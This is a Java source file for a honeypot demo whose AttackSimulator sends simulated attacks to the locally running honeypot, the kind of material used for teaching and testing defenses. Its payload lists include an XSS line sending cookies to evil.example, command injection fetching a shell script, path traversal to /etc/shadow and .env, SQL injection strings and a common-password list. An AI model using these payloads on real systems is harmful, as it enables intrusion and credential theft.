package pqh.honeypot;
import java.net.URI;
import java.net.URLEncoder;
import java.net.http.*;
import java.nio.charset.StandardCharsets;
import java.time.Duration;
import java.util.*;
import java.util.regex.Pattern;
import org.springframework.context.annotation.Profile;
import org.springframework.core.env.Environment;
import org.springframework.stereotype.Service;

/**
 * Plays an attacker (or a normal employee) against this running honeypot over real HTTP,
 * exactly as an outside client would. Each run uses its own test-range IP (RFC 5737) via the
 * loopback-only demo header, so the rules see distinct attackers. Demo mode only.
 */
@Service @Profile("honeypot")
public class AttackSimulator {
  public record Step(String request, int status, String result) {}
  public record Report(String attack, String attackerIp, String tool, int requests, Map<String, Integer> outcomes,
                       List<String> findings, List<Step> steps) {}

  static final List<String> COMMON_PASSWORDS = List.of("123456", "password", "123456789", "qwerty", "12345678", "111111", "admin",
      "letmein", "welcome", "monkey", "dragon", "iloveyou", "abc123", "football", "princess", "sunshine", "master", "shadow",
      "Password1", "Welcome1", "Summer2026!", "Winter2026!", "toor", "root", "changeme", "P@ssw0rd", "Passw0rd!", "admin123",
      "trustno1", "qwerty123");
  private static final Pattern DUMP_ROW = Pattern.compile("\\('([^']+)','([0-9a-f]{32})'");
  private static final Map<String, String> TOOLS = Map.ofEntries(
      Map.entry("bruteforce", "hydra/9.5"), Map.entry("dictionary", "Medusa/2.2"),
      Map.entry("spray", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"), Map.entry("stuffing", "python-requests/2.32"),
      Map.entry("rainbow", "Mozilla/5.0 (X11; Linux x86_64) rainbowcrack-client"), Map.entry("sqli", "sqlmap/1.8.4#stable"),
      Map.entry("xss", "Mozilla/5.0 (Windows NT 10.0) XSStrike/3.1"), Map.entry("cmdinjection", "commix/3.9-stable"),
      Map.entry("enumeration", "python-requests/2.32 (userenum)"), Map.entry("traversal", "curl/8.9.1"),
      Map.entry("scanner", "Nikto/2.5.0"), Map.entry("flood", "Go-http-client/1.1"),
      Map.entry("normal", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0"));

  private final Environment env; private final Random rnd = new Random();
  private final HttpClient http = HttpClient.newBuilder().connectTimeout(Duration.ofSeconds(3)).followRedirects(HttpClient.Redirect.NEVER).build();
  public AttackSimulator(Environment env) { this.env = env; }

  public static Set<String> kinds() { return TOOLS.keySet(); }

  public Report run(String kind) {
    if (!TOOLS.containsKey(kind)) throw new IllegalArgumentException("unknown attack: " + kind);
    String ip = kind.equals("normal") ? "10.20.30." + (10 + rnd.nextInt(200)) : (rnd.nextBoolean() ? "203.0.113." : "198.51.100.") + (1 + rnd.nextInt(250));
    Run r = new Run(ip, TOOLS.get(kind));
    switch (kind) {
      case "bruteforce" -> {
        r.note("Target: one account (alice), trying every 4-digit suffix in order.");
        for (int i = 0; i < 15; i++) r.login("alice", String.format("alice%04d", i));
      }
      case "dictionary" -> {
        r.note("Target: 'admin', using a list of the " + COMMON_PASSWORDS.size() + " most common passwords.");
        for (String p : COMMON_PASSWORDS) r.login("admin", p);
      }
      case "spray" -> {
        r.note("One likely password ('Winter2026!') tried against many usernames to dodge per-account lockouts.");
        for (String u : List.of("alice", "bob", "priya", "john", "maria", "david", "sara", "omar", "li.wei", "fatima", "kenji", "lucas"))
          r.login(u, "Winter2026!");
      }
      case "stuffing" -> {
        r.note("Replaying username:password pairs leaked from another site's breach.");
        String[][] combos = {{"alice", "alice1990"}, {"bob", "bobby!"}, {"j.smith", "Spring2024"}, {"maria.g", "maria123"}, {"dkhan", "Karachi#1"},
            {"tom", "tom12345"}, {"anna.k", "Anna2023!"}, {"peter", "qwerty"}, {"lena", "lena-lena"}, {"admin", "admin@123"}, {"root", "toor"}};
        for (String[] c : combos) r.login(c[0], c[1]);
      }
      case "rainbow" -> rainbow(r);
      case "sqli" -> {
        r.note("Injection strings in the login form and a URL-encoded UNION SELECT in a query string.");
        r.login("admin' OR '1'='1' -- ", "x");
        r.login("' UNION SELECT username,password_hash FROM portal_user -- ", "x");
        r.get("/portal/search?q=report%27%20UNION%20SELECT%20password_hash%20FROM%20portal_user--");
        r.get("/portal/search?q=1%2527%2520OR%2520%25271%2527%253D%25271");
      }
      case "xss" -> {
        r.note("Planting <script> payloads in the feedback form, hoping they run in a staff member's browser later.");
        for (String p : List.of("<script>alert(document.cookie)</script>", "<script>new Image().src='//evil.example/c?'+document.cookie</script>",
            "<img src=x onerror=alert(1)>", "\"><script>fetch('/backup/users.sql')</script>"))
          r.get("/portal/feedback?comment=" + enc(p));
      }
      case "cmdinjection" -> {
        r.note("Appending shell commands to a 'network diagnostic' field, trying to run them on the server.");
        for (String p : List.of("127.0.0.1; cat /etc/passwd", "8.8.8.8 && ls /app", "localhost; wget http://evil.example/shell.sh",
            "1.1.1.1 | curl http://evil.example"))
          r.get("/portal/ping?host=" + enc(p));
      }
      case "enumeration" -> {
        r.note("Probing the password-reset page with many usernames to learn which accounts actually exist.");
        for (String u : List.of("alice", "bob", "priya", "admin", "root", "john", "maria", "david", "sara", "omar", "li.wei", "fatima",
            "kenji", "lucas", "guest", "test", "oracle", "postgres", "ftp", "backup", "support", "info", "sales", "hr", "it",
            "webmaster", "noreply", "jenkins", "git", "deploy", "mysql", "nagios", "svc_report", "administrator", "demo"))
          r.get("/portal/reset?user=" + enc(u));
      }
      case "traversal" -> {
        r.note("Trying to escape the download folder to read system files.");
        for (String f : List.of("../../../../etc/passwd", "..%2f..%2f..%2fwindows%2fwin.ini", "%2e%2e%2f%2e%2e%2fapp%2f.env", "....//....//etc/shadow"))
          r.get("/portal/download?file=" + f);
      }
      case "scanner" -> {
        r.note("Automated vulnerability scanner walking well-known sensitive paths.");
        for (String p : List.of("/.env", "/.git/config", "/phpmyadmin", "/admin", "/wp-login.php", "/backup/users.sql", "/portal/status")) r.get(p);
      }
      case "flood" -> {
        r.note("45 rapid requests in a burst (application-layer flood).");
        for (int i = 0; i < 45; i++) r.get("/portal/status");
      }
      case "normal" -> {
        r.note("A real employee: one typo, then the correct password.");
        r.login("alice", "Sunrise#2025");
        r.login("alice", "Sunrise#2026");
      }
      default -> throw new IllegalArgumentException(kind);
    }
    return new Report(kind, ip, r.ua, r.steps.size(), r.outcomes, r.findings, r.steps);
  }

  /** Steal the decoy dump, crack it with a precomputed hash table, then log in with what was cracked. */
  private void rainbow(Run r) {
    String dump = r.get("/backup/users.sql");
    Map<String, String> table = new HashMap<>();
    for (String p : COMMON_PASSWORDS) table.put(PortalUserService.md5(p), p);
    r.note("Downloaded /backup/users.sql and built a lookup table of " + table.size() + " precomputed MD5 hashes.");
    var m = DUMP_ROW.matcher(dump == null ? "" : dump);
    List<String[]> cracked = new ArrayList<>();
    while (m.find()) {
      String plain = table.get(m.group(2));
      if (plain != null) { cracked.add(new String[]{m.group(1), plain}); r.note("Cracked " + m.group(1) + " -> " + plain + " (instant table lookup, no guessing)"); }
      else r.note("No match for " + m.group(1) + " - not in the table.");
    }
    for (String[] c : cracked) r.login(c[0], c[1]);
    r.note("Real employee passwords use salted PBKDF2, so this table is useless against them.");
  }

  private final class Run {
    final String ip, ua; final List<Step> steps = new ArrayList<>(); final List<String> findings = new ArrayList<>();
    final Map<String, Integer> outcomes = new LinkedHashMap<>();
    Run(String ip, String ua) { this.ip = ip; this.ua = ua; }
    void note(String s) { findings.add(s); }

    void login(String user, String pass) {
      String form = "username=" + enc(user) + "&password=" + enc(pass);
      var req = base(PortalController.LOGIN_PATH).header("Content-Type", "application/x-www-form-urlencoded")
          .POST(HttpRequest.BodyPublishers.ofString(form)).build();
      try {
        var res = http.send(req, HttpResponse.BodyHandlers.discarding());
        String loc = res.headers().firstValue("Location").orElse("");
        String out = loc.contains("/portal/home") ? "LOGGED IN" : loc.contains("/portal/admin") ? "LOGGED IN (decoy admin)"
            : loc.contains("e=locked") ? "LOCKED OUT" : "DENIED";
        add("POST login " + user + " / " + mask(pass), res.statusCode(), out);
      } catch (Exception e) { add("POST login " + user, 0, "ERROR " + e.getMessage()); }
    }
    String get(String path) {
      try {
        var res = http.send(base(path).GET().build(), HttpResponse.BodyHandlers.ofString());
        add("GET " + path, res.statusCode(), "HTTP " + res.statusCode());
        return res.body();
      } catch (Exception e) { add("GET " + path, 0, "ERROR " + e.getMessage()); return null; }
    }
    private HttpRequest.Builder base(String path) {
      return HttpRequest.newBuilder(URI.create(baseUrl() + path)).timeout(Duration.ofSeconds(10))
          .header("User-Agent", ua).header(ClientIp.HEADER, ip);
    }
    private void add(String req, int status, String result) { steps.add(new Step(req, status, result)); outcomes.merge(result, 1, Integer::sum); }
  }

  private String baseUrl() {
    String port = env.getProperty("local.server.port", env.getProperty("server.port", "8080"));
    return "http://127.0.0.1:" + port;
  }
  private static String enc(String s) { return URLEncoder.encode(s, StandardCharsets.UTF_8); }
  private static String mask(String p) { return p.length() <= 2 ? "**" : p.charAt(0) + "*".repeat(Math.min(6, p.length() - 2)) + p.charAt(p.length() - 1); }
}
